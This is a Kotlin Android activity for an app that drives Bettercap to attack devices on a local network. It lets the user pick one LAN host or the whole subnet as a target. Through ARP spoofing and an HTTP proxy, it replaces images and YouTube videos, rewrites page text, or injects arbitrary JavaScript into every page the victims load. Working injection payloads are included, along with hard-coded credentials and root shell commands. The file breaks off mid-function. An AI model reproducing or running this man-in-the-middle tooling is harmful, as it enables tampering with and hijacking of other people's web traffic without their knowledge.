package io.github.fabinhojcr.bettercap

import android.annotation.SuppressLint
import android.app.AlertDialog
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.DialogInterface
import android.content.Intent
import android.content.SharedPreferences
import android.graphics.Color
import android.graphics.Typeface
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.OpenableColumns
import android.text.InputType
import android.util.Base64
import android.util.Log
import android.util.TypedValue
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.webkit.HttpAuthHandler
import android.webkit.JavascriptInterface
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast
import androidx.activity.OnBackPressedCallback
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.FileProvider
import fi.iki.elonen.NanoHTTPD
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayInputStream
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.Inet4Address
import java.net.NetworkInterface
import java.net.Socket
import java.net.URL
import java.util.Collections
import java.util.Locale

class MainActivity : AppCompatActivity() {

    private lateinit var webView: WebView
    private val API_PORT = 8081
    private val UI_PORT = 8088
    private val TAG = "Bettercap"
    private var previewServer: AssetServer? = null
    private var mockApiServer: MockApiServer? = null
    private var mediaServer: ReplacementServer? = null
    private var mediaServerPort: Int = 0
    private var lastStartupError: String = ""
    private var updateDialog: AlertDialog? = null
    private var updateStatusText: TextView? = null
    private var updateProgressBar: ProgressBar? = null
    @Volatile private var updateInProgress = false
    private var hooksInjected = false
    private lateinit var prefs: SharedPreferences
    private lateinit var replaceDir: File
    private var replaceActive = false
    private var replaceMode = ""
    private var scriptDialogEditText: EditText? = null

    // Logcat contínuo
    @Volatile private var logcatActive = false
    private var logcatDialog: AlertDialog? = null

    private val pickImageLauncher = registerForActivityResult(ActivityResultContracts.OpenDocument()) { uri: Uri? ->
        if (uri != null) Thread { handlePickedFile(uri, "repl_image", "image") }.start()
    }
    private val pickVideoLauncher = registerForActivityResult(ActivityResultContracts.OpenDocument()) { uri: Uri? ->
        if (uri != null) Thread { handlePickedFile(uri, "repl_video", "video") }.start()
    }
    private val pickScriptLauncher = registerForActivityResult(ActivityResultContracts.OpenDocument()) { uri: Uri? ->
        if (uri != null) Thread { handlePickedScript(uri) }.start()
    }

    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        prefs = getSharedPreferences("bc_replace", MODE_PRIVATE)
        replaceDir = File(filesDir, "repl").also { it.mkdirs() }
        replaceActive = false
        replaceMode = ""
        prefs.edit().putBoolean("active", false).putString("mode", "").apply()
        startReplacementServerIfNeeded()

        webView = WebView(this).apply {
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            settings.databaseEnabled = true
            settings.allowFileAccess = false
            settings.allowContentAccess = false
            settings.mixedContentMode = android.webkit.WebSettings.MIXED_CONTENT_ALWAYS_ALLOW
            settings.mediaPlaybackRequiresUserGesture = false
            isFocusable = true
            isFocusableInTouchMode = true
            requestFocus(View.FOCUS_DOWN)

            addJavascriptInterface(object {
                @JavascriptInterface fun openLog() = runOnUiThread { showLogDialog() }
                @JavascriptInterface fun closeApp() = runOnUiThread { closeAndExit() }
                @JavascriptInterface fun openReplaceMenu() = runOnUiThread { showReplaceMenuDialog() }
                @JavascriptInterface fun openLogcat() = runOnUiThread { showLogcatDialog() }
                @JavascriptInterface fun startLogcat() = runOnUiThread { startContinuousLogcat() }
                @JavascriptInterface fun stopLogcat() = runOnUiThread { stopContinuousLogcat(saveDump = true) }
                @JavascriptInterface fun logcatStatus() = runOnUiThread {
                    Toast.makeText(this@MainActivity, if (logcatActive) "Logcat contínuo ATIVO" else "Logcat contínuo PARADO", Toast.LENGTH_SHORT).show()
                }
                @JavascriptInterface fun runDiag() {
                    Thread {
                        val out = collectDiagnostics()
                        runOnUiThread { webView.evaluateJavascript("showDiag(" + JSONObject.quote(out) + ");", null) }
                    }.start()
                }
                @JavascriptInterface fun checkForApkUpdate() {
                    if (updateInProgress) {
                        runOnUiThread { Toast.makeText(this@MainActivity, "Atualizacao ja em andamento...", Toast.LENGTH_SHORT).show() }
                        return
                    }
                    updateInProgress = true
                    runOnUiThread {
                        try {
                            try { updateDialog?.dismiss() } catch (_: Throwable) {}
                            createUpdateDialog().show()
                            updateDialogUi(null, "Consultando GitHub...", indeterminate = true)
                            Thread { performApkUpdateCheck() }.start()
                        } catch (t: Throwable) {
                            updateInProgress = false
                            Toast.makeText(this@MainActivity, "Erro: ${t.message}", Toast.LENGTH_LONG).show()
                        }
                    }
                }
            }, "Android")

            webViewClient = object : WebViewClient() {
                override fun onReceivedHttpAuthRequest(view: WebView?, handler: HttpAuthHandler?, host: String?, realm: String?) {
                    handler?.proceed("user", "pass")
                }
                override fun onPageFinished(view: WebView?, url: String?) {
                    super.onPageFinished(view, url)
                    Log.i(TAG, "Pagina carregada: $url")
                    if (url != null && url.startsWith("http://127.0.0.1:$UI_PORT") && !hooksInjected) {
                        hooksInjected = true
                        injectHydraHooks()
                        webView.postDelayed({ updateReplaceButtonStateJs() }, 1500)
                    }
                }
                override fun onReceivedError(view: WebView?, errorCode: Int, description: String?, failingUrl: String?) {
                    super.onReceivedError(view, errorCode, description, failingUrl)
                    Log.e(TAG, "Erro WebView: $errorCode - $description ($failingUrl)")
                }
            }
        }
        setContentView(webView)

        onBackPressedDispatcher.addCallback(this, object : OnBackPressedCallback(true) {
            override fun handleOnBackPressed() {
                if (webView.canGoBack()) webView.goBack() else showCloseConfirmation()
            }
        })

        webView.loadDataWithBaseURL("http://127.0.0.1/", buildSplashHtml(), "text/html", "UTF-8", null)

        Thread {
            try {
                val alreadyRunning = waitForPort(API_PORT, 500) && waitForPort(UI_PORT, 500)
                if (alreadyRunning) {
                    updateSplashStatus("Bettercap ja esta rodando...")
                } else {
                    updateSplashStatus("Iniciando motor Bettercap...")
                    if (startBettercap()) {
                        updateSplashStatus("Aguardando API REST (porta $API_PORT)...")
                        if (!waitForPort(API_PORT, 25000)) throw RuntimeException("api.rest nao respondeu em 25s")
                        updateSplashStatus("Carregando interface Hydra (porta $UI_PORT)...")
                        if (!waitForPort(UI_PORT, 15000)) throw RuntimeException("http.server nao respondeu em 15s")
                    } else {
                        updateSplashStatus("Modo visualizacao (sem root)...")
                        startMockApiServer()
                        startPreviewServer()
                        if (!waitForPort(API_PORT, 8000)) throw RuntimeException("mock nao respondeu")
                        if (!waitForPort(UI_PORT, 8000)) throw RuntimeException("preview nao respondeu")
                    }
                }
            } catch (t: Throwable) {
                lastStartupError = t.message ?: "Erro desconhecido"
                Log.e(TAG, "Startup error", t)
                updateSplashError(lastStartupError)
            }
            runOnUiThread { webView.loadUrl("http://127.0.0.1:$UI_PORT/") }
        }.start()
    }

    // ===================== LOGCAT CONTÍNUO =====================

    private fun startContinuousLogcat() {
        if (logcatActive) {
            Toast.makeText(this, "Logcat contínuo já está ativo", Toast.LENGTH_SHORT).show()
            return
        }
        Thread {
            val cmd = """
                export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:${'$'}PATH;
                pkill -f 'logcat.*logcat_cont' 2>/dev/null || true;
                rm -f /data/local/tmp/logcat_cont.log 2>/dev/null || true;
                ( logcat -v time -s Bettercap:V BC_CMD:V AndroidRuntime:E arp:V proxy:V iptables:V netd:V > /data/local/tmp/logcat_cont.log 2>&1 < /dev/null & );
                sleep 1;
                ps -A | grep -i logcat | grep -v grep | head -n 5;
                echo LOGCAT_STARTED
            """.trimIndent()
            val r = trySuCommand(cmd)
            if (r.ok && r.output.contains("LOGCAT_STARTED")) {
                logcatActive = true
                runOnUiThread {
                    Toast.makeText(this, "Logcat contínuo INICIADO", Toast.LENGTH_SHORT).show()
                }
            } else {
                runOnUiThread {
                    Toast.makeText(this, "Falha ao iniciar logcat: ${r.output.trim()}", Toast.LENGTH_LONG).show()
                }
            }
        }.start()
    }

    private fun stopContinuousLogcat(saveDump: Boolean) {
        if (!logcatActive && !saveDump) return
        Thread {
            val cmd = """
                export PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/usr/sbin:/usr/bin:${'$'}PATH;
                pkill -f 'logcat.*logcat_cont' 2>/dev/null || true;
                sleep 1;
                ls -la /data/local/tmp/logcat_cont.log 2>&1;
                echo LOGCAT_STOPPED
            """.trimIndent()
            val r = trySuCommand(cmd)
            logcatActive = false
            if (saveDump) {
                val out = collectFullDiagnostics()
                val saved = saveFileToDownloads("diag_bettercap.txt", out)
                runOnUiThread {
                    Toast.makeText(this, "Logcat parado. Dump salvo em: $saved", Toast.LENGTH_LONG).show()
                }
            } else {
                runOnUiThread {
                    Toast.makeText(this, "Logcat contínuo PARADO", Toast.LENGTH_SHORT).show()
                }
            }
        }.start()
    }

    // ===================== FIM LOGCAT CONTÍNUO =====================

    private fun startReplacementServerIfNeeded(): Boolean {
        if (mediaServer != null && mediaServerPort > 0) return true
        for (p in 8090..8099) {
            try {
                val srv = ReplacementServer(p, replaceDir)
                srv.start(NanoHTTPD.SOCKET_READ_TIMEOUT, false)
                mediaServer = srv
                mediaServerPort = p
                Log.i(TAG, "ReplacementServer na porta $p")
                return true
            } catch (t: Throwable) { Log.w(TAG, "Porta $p ocupada: ${t.message}") }
        }
        return false
    }

    private fun showReplaceMenuDialog() {
        val d = resources.displayMetrics.density
        fun dp(v: Int) = (v * d).toInt()
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#151515"))
            setPadding(dp(8), dp(8), dp(8), dp(8))
        }
        root.addView(TextView(this).apply {
            text = if (replaceActive) "Substituir Conteudo (ativo: ${replaceModeLabel()})" else "Substituir Conteudo"
            setTextColor(Color.WHITE); textSize = 17f; setTypeface(Typeface.DEFAULT, Typeface.BOLD)
            setPadding(dp(12), dp(8), dp(12), dp(12))
        })

        fun row(icon: String, title: String, desc: String, color: Int, fn: () -> Unit) {
            val r = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL; gravity = Gravity.CENTER_VERTICAL; isClickable = true
                setPadding(dp(12), dp(12), dp(12), dp(12))
            }
            try {
                val v = TypedValue(); theme.resolveAttribute(android.R.attr.selectableItemBackground, v, true)
                r.setBackgroundResource(v.resourceId)
            } catch (_: Throwable) {}
            r.addView(TextView(this).apply {
                text = icon; setTextColor(Color.parseColor("#888888")); textSize = 22f; gravity = Gravity.CENTER
                layoutParams = LinearLayout.LayoutParams(dp(36), ViewGroup.LayoutParams.WRAP_CONTENT)
            })
            val tx = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL; layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
            }
            tx.addView(TextView(this).apply { text = title; setTextColor(color); textSize = 16f })
            tx.addView(TextView(this).apply { text = desc; setTextColor(Color.parseColor("#AAAAAA")); textSize = 13f; setPadding(0, dp(2), 0, 0) })
            r.addView(tx)
            r.setOnClickListener { fn() }
            root.addView(r)
            root.addView(View(this).apply {
                setBackgroundColor(Color.parseColor("#2A2A2A"))
                layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(1))
            })
        }

        val blue = Color.parseColor("#33B5E5")
        row("▣", "Substituir Imagens", "Substitua todas as imagens em paginas web com a especificada.", blue) {
            pickTargetThen { launchImageReplacement(it) }
        }
        row("▶", "Substituir Videos", "Substituir todos os videos do youtube em paginas web com o especificado.", blue) {
            pickTargetThen { launchVideoReplacement(it) }
        }
        row("✎", "Injetar Script", "Injetar um javascript em cada pagina da Web visitada.", blue) {
            pickTargetThen { launchScriptReplacement(it) }
        }
        row("≡", "Filtro Personalizado", "Substituir texto personalizado em paginas da Web com o especificado.", blue) {
            pickTargetThen { launchCustomFilterReplacement(it) }
        }
        if (replaceActive) {
            row("✕", "Desativar substituicao", "Parar http.proxy e arp.spoof.", Color.parseColor("#FF5555")) { deactivateReplace() }
        }
        AlertDialog.Builder(this).setView(ScrollView(this).apply { addView(root) }).create().show()
    }

    private fun launchImageReplacement(ip: String?) { prefs.edit().putString("pending_target", ip ?: "").apply(); pickImageLauncher.launch(arrayOf("image/*")) }
    private fun launchVideoReplacement(ip: String?) { prefs.edit().putString("pending_target", ip ?: "").apply(); pickVideoLauncher.launch(arrayOf("video/*")) }
    private fun launchScriptReplacement(ip: String?) { prefs.edit().putString("pending_target", ip ?: "").apply(); showInjectScriptDialog() }
    private fun launchCustomFilterReplacement(ip: String?) { prefs.edit().putString("pending_target", ip ?: "").apply(); showCustomFilterDialog() }

    private fun pickTargetThen(onPicked: (String?) -> Unit) {
        Thread {
            val hosts = fetchLanHosts()
            runOnUiThread {
                val d = resources.displayMetrics.density
                fun dp(v: Int) = (v * d).toInt()
                val root = LinearLayout(this).apply {
                    orientation = LinearLayout.VERTICAL; setBackgroundColor(Color.parseColor("#151515"))
                    setPadding(dp(16), dp(12), dp(16), dp(8))
                }
                root.addView(TextView(this).apply { text = "Escolher alvo"; setTextColor(Color.WHITE); textSize = 18f; setTypeface(Typeface.DEFAULT, Typeface.BOLD) })
                root.addView(TextView(this).apply { text = "Selecione o dispositivo que recebera o ARP spoof e o proxy."; setTextColor(Color.parseColor("#AAAAAA")); textSize = 13f; setPadding(0, dp(4), 0, dp(8)) })

                val scroll = ScrollView(this).apply { layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(300)) }
                val list = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
                scroll.addView(list)
                var dlg: AlertDialog? = null

                fun add(label: String, ip: String?, extra: String) {
                    val r = LinearLayout(this).apply {
                        orientation = LinearLayout.VERTICAL; isClickable = true; isFocusable = true
                        setPadding(dp(10), dp(12), dp(10), dp(12))
                    }
                    try {
                        val v = TypedValue(); theme.resolveAttribute(android.R.attr.selectableItemBackground, v, true)
                        r.setBackgroundResource(v.resourceId)
                    } catch (_: Throwable) {}
                    r.addView(TextView(this).apply { text = label; setTextColor(Color.WHITE); textSize = 15f })
                    r.addView(TextView(this).apply { text = extra; setTextColor(Color.parseColor("#AAAAAA")); textSize = 12f })
                    r.setOnClickListener {
                        try { dlg?.dismiss() } catch (_: Throwable) {}
                        onPicked(ip)
                    }
                    list.addView(r)
                }

                add("Todos os dispositivos", null, "Ataca a sub-rede inteira")
                for (h in hosts) {
                    val ip = h.optString("_target_ip", "")
                    if (ip.isEmpty()) continue
                    val mac = h.optString("mac", "?")
                    val host = h.optString("hostname", "")
                    add(ip, ip, "MAC: $mac  Host: $host")
                }
                if (hosts.isEmpty()) {
                    list.addView(TextView(this).apply {
                        text = "Nenhum host IPv4 encontrado.\nAtive net.probe/net.recon na aba LAN."
                        setTextColor(Color.parseColor("#FFAA00")); textSize = 13f; setPadding(dp(8), dp(12), dp(8), dp(8))
                    })
                }
                root.addView(scroll)
                dlg = AlertDialog.Builder(this).setView(root).setNegativeButton("Cancelar", null).create()
                dlg?.show()
            }
        }.start()
    }

    private fun fetchLanHosts(): List<JSONObject> {
        val list = ArrayList<JSONObject>()
        try {
            val c = (URL("http://127.0.0.1:$API_PORT/api/session").openConnection() as HttpURLConnection).apply {
                requestMethod = "GET"; connectTimeout = 5000; readTimeout = 10000
                setRequestProperty("Accept", "application/json")
                setRequestProperty("Authorization", "Basic " + Base64.encodeToString("user:pass".toByteArray(), Base64.NO_WRAP))
            }
            val body = if (c.responseCode in 200..299) c.inputStream.bufferedReader().readText() else ""
            c.disconnect()
            if (body.isNotEmpty()) {
                val obj = JSONObject(body)
                val gw = obj.optJSONObject("gateway")?.optString("ipv4", "") ?: ""
                val arr = obj.optJSONObject("lan")?.optJSONArray("hosts")
                if (arr != null) {
                    for (i in 0 until arr.length()) {
                        val h = arr.getJSONObject(i)
                        val ip = h.optString("ipv4", "").ifEmpty { h.optString("ip", "") }
                        if (ip.isEmpty() || ip.contains(":") || ip == gw) continue
                        h.put("_target_ip", ip)
                        list.add(h)
                    }
                }
            }
        } catch (t: Throwable) { Log.w(TAG, "fetchLanHosts: ${t.message}") }
        return list
    }

    private fun replaceModeLabel() = when (replaceMode) {
        "image" -> "Imagens"; "video" -> "Videos"; "script" -> "Script"; "custom" -> "Filtro Personalizado"; else -> replaceMode
    }

    private fun showInjectScriptDialog() {
        val d = resources.displayMetrics.density
        fun dp(v: Int) = (v * d).toInt()
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; setBackgroundColor(Color.parseColor("#151515"))
            setPadding(dp(16), dp(12), dp(16), dp(8))
        }
        layout.addView(Button(this).apply { text = "Escolher arquivo .js"; setOnClickListener { pickScriptLauncher.launch(arrayOf("*/*")) } })
        val et = EditText(this).apply {
            hint = "Codigo JavaScript..."
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_FLAG_MULTI_LINE
            minLines = 6; gravity = Gravity.TOP or Gravity.START
            setTextColor(Color.WHITE); setHintTextColor(Color.parseColor("#888888"))
            setBackgroundColor(Color.parseColor("#1E1E1E")); setPadding(dp(8), dp(8), dp(8), dp(8)); typeface = Typeface.MONOSPACE
            val f = File(replaceDir, "repl_script.js")
            if (f.exists()) try { setText(f.readText(Charsets.UTF_8)) } catch (_: Throwable) {}
        }
        layout.addView(et, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(180)))
        scriptDialogEditText = et
        val dlg = AlertDialog.Builder(this).setTitle("Injetar Script").setView(layout).setPositiveButton("Ativar", null).setNegativeButton("Cancelar", null).create()
        dlg.setOnShowListener {
            dlg.getButton(DialogInterface.BUTTON_POSITIVE)?.setOnClickListener {
                val code = et.text.toString()
                if (code.trim().isEmpty()) { Toast.makeText(this, "Digite o codigo JS", Toast.LENGTH_SHORT).show(); return@setOnClickListener }
                Thread {
                    try {
                        File(replaceDir, "repl_script.js").writeText(code, Charsets.UTF_8)
                        val t = prefs.getString("pending_target", "") ?: ""
                        activateReplaceMode("script", t.ifEmpty { null })
                        runOnUiThread { Toast.makeText(this, "Script ativado", Toast.LENGTH_SHORT).show(); dlg.dismiss() }
                    } catch (e: Throwable) { runOnUiThread { Toast.makeText(this, "Erro: ${e.message}", Toast.LENGTH_LONG).show() } }
                }.start()
            }
        }
        dlg.setOnDismissListener { scriptDialogEditText = null }
        dlg.show()
    }

    private fun showCustomFilterDialog() {
        val d = resources.displayMetrics.density
        fun dp(v: Int) = (v * d).toInt()
        val sc = ScrollView(this).apply { setBackgroundColor(Color.parseColor("#202124")) }
        val root = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(dp(18), dp(16), dp(18), dp(12)) }
        sc.addView(root)
        root.addView(TextView(this).apply { text = "Filtro Personalizado"; setTextColor(Color.WHITE); textSize = 20f; setTypeface(Typeface.DEFAULT, Typeface.BOLD) })
        root.addView(TextView(this).apply {
            text = "Digite um filtro de substituicao personalizado, incluindo uma string simples ou expressoes regulares."
            setTextColor(Color.parseColor("#CCCCCC")); textSize = 13f; setPadding(0, dp(8), 0, dp(16))
        })
        val hdr = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL; gravity = Gravity.CENTER_VERTICAL }
        hdr.addView(TextView(this).apply { text = "DE"; setTextColor(Color.parseColor("#4DB8FF")); textSize = 13f; setTypeface(Typeface.DEFAULT, Typeface.BOLD); layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f) })
        hdr.addView(TextView(this).apply { text = "PARA"; setTextColor(Color.parseColor("#4DB8FF")); textSize = 13f; setTypeface(Typeface.DEFAULT, Typeface.BOLD); layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f); gravity = Gravity.CENTER_HORIZONTAL })
        root.addView(hdr)

        val rows = 7
        val deFields = ArrayList<EditText>(rows)
        val paraFields = ArrayList<EditText>(rows)
        var saved: JSONArray? = null
        try { val s = prefs.getString("custom_pairs", "") ?: ""; if (s.isNotEmpty()) saved = JSONArray(s) } catch (_: Throwable) {}

        for (i in 0 until rows) {
            val row = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL; gravity = Gravity.CENTER_VERTICAL; setPadding(0, dp(10), 0, 0) }
            val lc = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f); setPadding(0, 0, dp(8), 0) }
            val etDe = EditText(this).apply { inputType = InputType.TYPE_CLASS_TEXT; setTextColor(Color.WHITE); textSize = 14f; setSingleLine(true); setBackgroundColor(Color.TRANSPARENT); setPadding(0, dp(4), 0, dp(4)) }
            lc.addView(etDe)
            lc.addView(View(this).apply { setBackgroundColor(Color.parseColor("#BBBBBB")); layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(1)) })
            val rc = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f); setPadding(dp(8), 0, 0, 0) }
            val etPara = EditText(this).apply { inputType = InputType.TYPE_CLASS_TEXT; setTextColor(Color.WHITE); textSize = 14f; setSingleLine(true); setBackgroundColor(Color.TRANSPARENT); setPadding(0, dp(4), 0, dp(4)) }
            rc.addView(etPara)
            rc.addView(View(this).apply { setBackgroundColor(Color.parseColor("#BBBBBB")); layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(1)) })
            if (saved != null && i < saved.length()) try { val p = saved.getJSONArray(i); etDe.setText(p.optString(0, "")); etPara.setText(p.optString(1, "")) } catch (_: Throwable) {}
            deFields.add(etDe); paraFields.add(etPara)
            row.addView(lc); row.addView(rc); root.addView(row)
        }

        val dlg = AlertDialog.Builder(this).setView(sc).setNegativeButton("CANCELAR", null).setPositiveButton("OK", null).create()
        dlg.setOnShowListener {
            dlg.getButton(DialogInterface.BUTTON_POSITIVE)?.setOnClickListener {
                val pairs = JSONArray(); var count = 0
                for (i in 0 until rows) {
                    val de = deFields[i].text.toString(); val pa = paraFields[i].text.toString()
                    if (de.isNotEmpty()) { count++; pairs.put(JSONArray().put(de).put(pa)) }
                }
                if (count == 0) { Toast.makeText(this, "Preencha ao menos uma linha DE/PARA", Toast.LENGTH_SHORT).show(); return@setOnClickListener }
                prefs.edit().putString("custom_pairs", pairs.toString()).apply()
                Thread {
                    try {
                        val t = prefs.getString("pending_target", "") ?: ""
                        activateReplaceMode("custom", t.ifEmpty { null })
                        runOnUiThread { Toast.makeText(this, "Filtro ativado ($count regras)", Toast.LENGTH_SHORT).show(); dlg.dismiss() }
                    } catch (e: Throwable) { runOnUiThread { Toast.makeText(this, "Erro: ${e.message}", Toast.LENGTH_LONG).show() } }
                }.start()
            }
        }
        dlg.show()
    }

    private fun handlePickedFile(uri: Uri, baseName: String, mode: String) {
        try {
            val mime = contentResolver.getType(uri)
            val ext = resolveExtension(mime, getFileName(uri))
            replaceDir.listFiles()?.forEach { if (it.name.startsWith("$baseName.")) try { it.delete() } catch (_: Throwable) {} }
            val target = File(replaceDir, "$baseName.$ext")
            contentResolver.openInputStream(uri)?.use { inp -> FileOutputStream(target).use { out -> inp.copyTo(out) } }
                ?: throw RuntimeException("Nao foi possivel abrir o arquivo")
            if (mode == "image") prefs.edit().putString("img_file", target.name).apply()
            else prefs.edit().putString("vid_file", target.name).apply()
            val t = prefs.getString("pending_target", "") ?: ""
            activateReplaceMode(mode, t.ifEmpty { null })
            runOnUiThread { Toast.makeText(this, "${if (mode == "image") "Imagens" else "Videos"} substituidos por ${target.name}", Toast.LENGTH_LONG).show() }
        } catch (e: Throwable) {
            Log.e(TAG, "handlePickedFile", e)
            runOnUiThread { Toast.makeText(this, "Erro ao copiar: ${e.message}", Toast.LENGTH_LONG).show() }
        }
    }

    private fun handlePickedScript(uri: Uri) {
        try {
            val text = contentResolver.openInputStream(uri)?.use { it.bufferedReader(Charsets.UTF_8).readText() }
                ?: throw RuntimeException("Nao foi possivel ler o arquivo")
            val et = scriptDialogEditText
            if (et != null) runOnUiThread { et.setText(text); Toast.makeText(this, "Arquivo carregado. Toque em Ativar.", Toast.LENGTH_SHORT).show() }
            else {
                File(replaceDir, "repl_script.js").writeText(text, Charsets.UTF_8)
                val t = prefs.getString("pending_target", "") ?: ""
                activateReplaceMode("script", t.ifEmpty { null })
                runOnUiThread { Toast.makeText(this, "Script ativado", Toast.LENGTH_SHORT).show() }
            }
        } catch (e: Throwable) {
            Log.e(TAG, "handlePickedScript", e)
            runOnUiThread { Toast.makeText(this, "Erro ao ler script: ${e.message}", Toast.LENGTH_LONG).show() }
        }
    }

    private fun getFileName(uri: Uri): String? {
        var name: String? = null
        try { contentResolver.query(uri, arrayOf(OpenableColumns.DISPLAY_NAME), null, null, null)?.use { c -> if (c.moveToFirst()) name = c.getString(c.getColumnIndex(OpenableColumns.DISPLAY_NAME)) } } catch (_: Throwable) {}
        return name
    }

    private fun resolveExtension(mime: String?, displayName: String?): String {
        val m = (mime ?: "").lowercase(Locale.US)
        when {
            m.contains("jpeg") || m.contains("jpg") -> return "jpg"; m.contains("png") -> return "png"; m.contains("gif") -> return "gif"
            m.contains("webp") -> return "webp"; m.contains("bmp") -> return "bmp"; m.contains("svg") -> return "svg"
            m.contains("mp4") -> return "mp4"; m.contains("webm") -> return "webm"; m.contains("ogg") -> return "ogv"
            m.contains("quicktime") -> return "mov"; m.contains("matroska") -> return "mkv"; m.contains("3gpp") -> return "3gp"
        }
        val n = displayName ?: ""; val dot = n.lastIndexOf('.')
        if (dot in 0 until n.length - 1) { val ext = n.substring(dot + 1).lowercase(Locale.US); if (ext.matches(Regex("[a-z0-9]{2,5}"))) return ext }
        return if (m.startsWith("image/")) "img" else "bin"
    }

    private fun getLocalIpAddress(): String {
        try {
            val nifs = Collections.list(NetworkInterface.getNetworkInterfaces())
            val pref = listOf("wlan", "eth", "en", "ap")
            val sorted = nifs.sortedByDescending { n -> if (pref.any { n.name.lowercase(Locale.US).startsWith(it) }) 1 else 0 }
            var fallback: String? = null
            for (nif in sorted) {
                if (!nif.isUp || nif.isLoopback) continue
                for (addr in Collections.list(nif.inetAddresses)) {
                    if (addr is Inet4Address && !addr.isLoopbackAddress) {
                        if (addr.isSiteLocalAddress) return addr.hostAddress ?: "127.0.0.1"
                        if (!addr.isLinkLocalAddress && fallback == null) fallback = addr.hostAddress
                    }
                }
            }
            return fallback ?: "127.0.0.1"
        } catch (_: Throwable) { return "127.0.0.1" }
    }

    private fun sanitizeInlineScript(js: String) = js.replace(Regex("(?i)</script"), "<\\/script")

    private fun buildImageInjectHtml(url: String): String {
        val u = JSONObject.quote(url)
        val js = "(function(){var U=$u;function run(){var imgs=document.getElementsByTagName('img');for(var i=0;i<imgs.length;i++){try{imgs[i].removeAttribute('srcset');imgs[i].removeAttribute('sizes');imgs[i].src=U;}catch(e){}}var ss=document.getElementsByTagName('source');for(var j=ss.length-1;j>=0;j--){try{if(ss[j].parentNode&&ss[j].parentNode.nodeName==='PICTURE')ss[j].parentNode.removeChild(ss[j]);}catch(e){}}}if(document.readyState==='loading')document.addEventListener('DOMContentLoaded',run);else run();window.addEventListener('load',run);setInterval(run,800);})();"
        return "<style>img{content:url(" + JSONObject.quote(url) + ") !important;}</style><script>" + sanitizeInlineScript(js) + "</script>"
    }

    private fun buildVideoInjectHtml(url: String): String {
        val u = JSONObject.quote(url)
        val js = "(function(){var V=$u;function mk(w,h){var v=document.createElement('video');v.src=V;v.controls=true;v.autoplay=true;v.muted=true;v.loop=true;v.setAttribute('data-bc-replaced','1');if(w)v.width=w;if(h)v.height=h;v.style.maxWidth='100%';return v;}function run(){var els=document.querySelectorAll('iframe[src*=\"youtube.com\"],iframe[src*=\"youtu.be\"],iframe[src*=\"youtube-nocookie.com\"],embed[src*=\"youtube\"],object[data*=\"youtube\"]');for(var i=0;i<els.length;i++){var el=els[i];if(el.getAttribute&&el.getAttribute('data-bc-replaced'))continue;var w=el.getAttribute('width'),h=el.getAttribute('height');var v=mk(w,h);el.setAttribute('data-bc-replaced','1');if(el.parentNode)el.parentNode.replaceChild(v,el);}var vids=document.getElementsByTagName('video');for(var j=0;j<vids.length;j++){try{if(vids[j].getAttribute('data-bc-replaced')==='1')continue;vids[j].src=V;vids[j].muted=true;vids[j].autoplay=true;vids[j].controls=true;vids[j].setAttribute('data-bc-replaced','1');}catch(e){}}var lks=document.querySelectorAll('a[href*=\"youtube.com/watch\"],a[href*=\"youtu.be/\"]');for(var k=0;k<lks.length;k++){try{lks[k].href=V;}catch(e){}}}if(document.readyState==='loading')document.addEventListener('DOMContentLoaded',run);else run();window.addEventListener('load',run);setInterval(run,1000);})();"
        return "<script>" + sanitizeInlineScript(js) + "</script>"
    }

    private fun buildCustomFilterInjectHtml(pairsJson: String): String {
        val p = JSONObject.quote(pairsJson)
